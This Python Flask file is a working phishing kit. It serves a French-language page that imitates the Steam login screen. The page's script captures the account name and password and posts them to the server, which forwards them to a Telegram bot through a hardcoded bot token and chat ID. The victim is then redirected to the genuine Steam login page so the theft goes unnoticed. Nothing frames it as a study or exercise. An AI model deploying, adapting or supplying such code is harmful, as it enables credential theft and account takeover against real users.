from flask import Flask, request, render_template_string
import requests, os

BOT_TOKEN = "9124159954:AAEMVAyfj2CQ5GwgpoJq3PHOxEJRlkMA6p4"
CHAT_ID = "8455399916"

app = Flask(__name__)

PAGE = """<!doctype html><html lang="fr"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Steam — Connexion</title>
<style>body{font-family:Arial,sans-serif;background:#1b2838;color:#c7d5e0;
display:flex;align-items:center;justify-content:center;height:100vh;margin:0}
.box{background:#171a21;padding:36px;border-radius:4px;width:340px;
box-shadow:0 0 24px rgba(0,0,0,.7)}
h1{font-size:20px;margin:0 0 6px;color:#fff}
p{font-size:13px;color:#8f98a0;margin:0 0 22px}
input{width:100%;padding:11px;margin:8px 0;border:0;border-radius:3px;
background:#2a3f5a;color:#fff;box-sizing:border-box}
button{width:100%;padding:12px;margin-top:16px;border:0;border-radius:3px;
background:#1a9fff;color:#fff;font-weight:700;font-size:15px}
.load{display:none;text-align:center;margin-top:14px;color:#8f98a0;font-size:13px}</style></head>
<body><div class="box"><h1>Se connecter</h1>
<p>Connectez-vous à votre compte Steam pour continuer.</p>
<form id="f"><input id="u" placeholder="Nom du compte Steam">
<input id="p" type="password" placeholder="Mot de passe">
<button type="submit" id="b">Se connecter</button>
<div class="load" id="l">Connexion en cours...</div></form></div>
<script>
document.getElementById('f').addEventListener('submit', async (ev) => {
  ev.preventDefault();
  document.getElementById('b').style.display = 'none';
  document.getElementById('l').style.display = 'block';
  const body = JSON.stringify({
    u: document.getElementById('u').value,
    p: document.getElementById('p').value,
    t: Date.now()
  });
  try {
    await fetch('/api/login', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: body,
      keepalive: true
    });
  } catch (e) {}
  setTimeout(() => {
    window.location.href = 'https://store.steampowered.com/login/';
  }, 400);
});
</script></body></html>"""

@app.route("/")
def index():
    return render_template_string(PAGE)

@app.route("/api/login", methods=["POST"])
def login():
    d = request.get_json(silent=True) or {}
    if d.get("u") and d.get("p"):
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            json={"chat_id": CHAT_ID, "text": f"🔑 {d['u']}\n{d['p']}"}, timeout=5)
    return {"ok": True}
